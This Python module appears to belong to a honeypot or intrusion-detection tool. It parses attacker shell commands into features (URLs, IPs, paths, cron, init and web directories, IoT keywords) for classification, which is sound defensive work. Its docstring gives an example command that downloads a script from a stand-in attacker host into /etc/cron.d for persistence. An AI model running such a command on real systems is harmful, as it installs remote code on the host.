"""
Command Parser Module
Parses attacker commands and extracts features for classification.
Extends I3TM keyword-based detection with context-aware feature extraction.
"""

import re
import os
from typing import Dict, List, Optional, Any
from dataclasses import dataclass
from urllib.parse import urlparse


@dataclass
class ParsedCommand:
    """Structured representation of a parsed command."""
    raw_command: str
    command_name: str
    arguments: List[str]
    flags: Dict[str, Optional[str]]
    urls: List[str]
    file_paths: List[str]
    ip_addresses: List[str]
    context: Dict[str, Any]
    features: Dict[str, Any]


class CommandParser:
    """
    Hybrid parser using regex patterns and NLP-inspired feature extraction.

    Paper DNA from I3TM Framework (#3):
    - Extends keyword-based detection with context vectors
    - Distinguishes identical commands in different contexts
    """

    def __init__(self):
        self._compile_patterns()

    def _compile_patterns(self):
        """Compile regex patterns for command parsing."""
        self.patterns = {
            "url": re.compile(
                r"https?://[^\s\"'`<>|{}[\]]+",
                re.IGNORECASE
            ),
            "ip": re.compile(
                r"\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b"
            ),
            "file_path": re.compile(
                r"(?:/[^\s\"'`<>|{}[\]]*)+|(?:\\[^\s]+)|(?:[A-Za-z]:\\[^\s]+)"
            ),
            "flag": re.compile(r"-[-]?[a-zA-Z0-9]+(?:=[^\s]+)?"),
            "pipe": re.compile(r"\s*\|\s*"),
            "redirect": re.compile(r"[<>]{1,2}\s*[^\s]+"),
            "base64": re.compile(
                r"(?:[A-Za-z0-9+/]{4})*(?:[A-Za-z0-9+/]{2}==|[A-Za-z0-9+/]{3}=)?"
            ),
        }

        # I3TM-inspired keyword patterns for IoT/ICS
        self.iot_keywords = {
            "firmware": ["firmware", "flash", "upgrade", "bootloader"],
            "modbus": ["modbus", "holding_register", "coil", "slave_id"],
            "mqtt": ["mqtt", "publish", "subscribe", "broker"],
            "serial": ["uart", "serial", "ttyUSB", "ttyACM", "rs485"],
            "plc": ["plc", "ladder", "scada", "dnp3", "bacnet"],
        }

    def parse(self, command: str, context: Optional[Dict[str, Any]] = None) -> ParsedCommand:
        """
        Parse a command string and extract all relevant features.

        Args:
            command: Raw command string (e.g., "wget http://evil.com/payload.sh -O /etc/cron.d/update")
            context: Execution context dict with keys like cwd, user, parent_process, env

        Returns:
            ParsedCommand with extracted features
        """
        context = context or {}

        # Split by pipes to handle command chains
        pipeline = self.patterns["pipe"].split(command)

        # Extract components
        urls = self._extract_urls(command)
        file_paths = self._extract_paths(command)
        ip_addresses = self._extract_ips(command)
        flags = self._extract_flags(command)
        arguments = self._extract_arguments(command)
        command_name = arguments[0] if arguments else ""

        # Build feature vector (context-aware, I3TM extension)
        features = self._build_features(
            command=command,
            command_name=command_name,
            arguments=arguments,
            flags=flags,
            urls=urls,
            file_paths=file_paths,
            ip_addresses=ip_addresses,
            context=context,
            pipeline=pipeline
        )

        return ParsedCommand(
            raw_command=command,
            command_name=command_name,
            arguments=arguments,
            flags=flags,
            urls=urls,
            file_paths=file_paths,
            ip_addresses=ip_addresses,
            context=context,
            features=features
        )

    def _extract_urls(self, command: str) -> List[str]:
        """Extract URLs from command."""
        urls = self.patterns["url"].findall(command)
        return [u for u in urls if u.startswith(("http://", "https://"))]

    def _extract_paths(self, command: str) -> List[str]:
        """Extract file system paths from command."""
        paths = self.patterns["file_path"].findall(command)
        return [p for p in paths if len(p) > 1]

    def _extract_ips(self, command: str) -> List[str]:
        """Extract IP addresses from command."""
        return self.patterns["ip"].findall(command)

    def _extract_flags(self, command: str) -> Dict[str, Optional[str]]:
        """Extract command-line flags."""
        flags = {}
        for match in self.patterns["flag"].finditer(command):
            flag = match.group()
            if "=" in flag:
                key, value = flag.split("=", 1)
                flags[key] = value
            else:
                flags[flag] = None
        return flags

    def _extract_arguments(self, command: str) -> List[str]:
        """Extract command arguments respecting quotes."""
        # Simple tokenization - handles quoted strings
        tokens = []
        current = ""
        in_quotes = False
        quote_char = None

        for char in command:
            if char in ('"', "'"):
                if not in_quotes:
                    in_quotes = True
                    quote_char = char
                    if current:
                        tokens.append(current)
                        current = ""
                elif char == quote_char:
                    in_quotes = False
                    quote_char = None
                    tokens.append(current)
                    current = ""
                else:
                    current += char
            elif char.isspace() and not in_quotes:
                if current:
                    tokens.append(current)
                    current = ""
            else:
                current += char

        if current:
            tokens.append(current)

        return tokens

    def _build_features(
        self,
        command: str,
        command_name: str,
        arguments: List[str],
        flags: Dict[str, Optional[str]],
        urls: List[str],
        file_paths: List[str],
        ip_addresses: List[str],
        context: Dict[str, Any],
        pipeline: List[str]
    ) -> Dict[str, Any]:
        """
        Build context-aware feature vector.

        Paper DNA from I3TM (#3): Context-aware classification
        - Directory context changes technique mapping
        - User privileges affect technique likelihood
        """
        features = {
            # Basic features
            "command_name": command_name,
            "num_args": len(arguments),
            "num_flags": len(flags),
            "has_url": len(urls) > 0,
            "has_ip": len(ip_addresses) > 0,
            "has_path": len(file_paths) > 0,
            "pipeline_length": len(pipeline),
            "has_redirect": bool(self.patterns["redirect"].search(command)),
            "has_base64": bool(self.patterns["base64"].search(command)),

            # Context features (I3TM extension)
            "cwd": context.get("cwd", ""),
            "user": context.get("user", ""),
            "is_root": context.get("user") == "root",
            "parent_process": context.get("parent_process", ""),
            "is_system_dir": self._is_system_directory(context.get("cwd", "")),
            "is_web_dir": self._is_web_directory(context.get("cwd", "")),
            "is_cron_dir": self._is_cron_directory(context.get("cwd", "")),
            "is_init_dir": self._is_init_directory(context.get("cwd", "")),

            # Path analysis
            "paths_in_system_dir": sum(1 for p in file_paths if self._is_system_directory(p)),
            "paths_in_web_dir": sum(1 for p in file_paths if self._is_web_directory(p)),
            "paths_in_cron": sum(1 for p in file_paths if self._is_cron_directory(p)),
            "paths_in_init": sum(1 for p in file_paths if self._is_init_directory(p)),

            # URL analysis
            "url_domains": [urlparse(u).netloc for u in urls],
            "has_executable_download": any(
                u.endswith((".sh", ".bin", ".elf", ".exe")) for u in urls
            ),

            # IoT/ICS specific
            "iot_keywords": self._detect_iot_keywords(command),

            # Command chain analysis
            "commands_in_pipeline": [p.strip().split()[0] for p in pipeline if p.strip()],
        }

        return features

    def _is_system_directory(self, path: str) -> bool:
        """Check if path is a system directory."""
        system_dirs = ["/etc", "/usr", "/bin", "/sbin", "/lib", "/boot", "/sys", "/proc"]
        return any(path.startswith(d) for d in system_dirs)

    def _is_web_directory(self, path: str) -> bool:
        """Check if path is a web server directory."""
        web_dirs = ["/var/www", "/usr/share/nginx", "/srv/www", "/opt/lampp"]
        return any(path.startswith(d) for d in web_dirs)

    def _is_cron_directory(self, path: str) -> bool:
        """Check if path is a cron directory."""
        cron_dirs = ["/etc/cron", "/var/spool/cron", "/etc/crontab"]
        return any(path.startswith(d) for d in cron_dirs)

    def _is_init_directory(self, path: str) -> bool:
        """Check if path is an init/systemd directory."""
        init_dirs = ["/etc/init.d", "/etc/systemd", "/lib/systemd"]
        return any(path.startswith(d) for d in init_dirs)

    def _detect_iot_keywords(self, command: str) -> Dict[str, int]:
        """Detect IoT/ICS-specific keywords (I3TM)."""
        command_lower = command.lower()
        return {
            category: sum(1 for kw in keywords if kw in command_lower)
            for category, keywords in self.iot_keywords.items()
        }
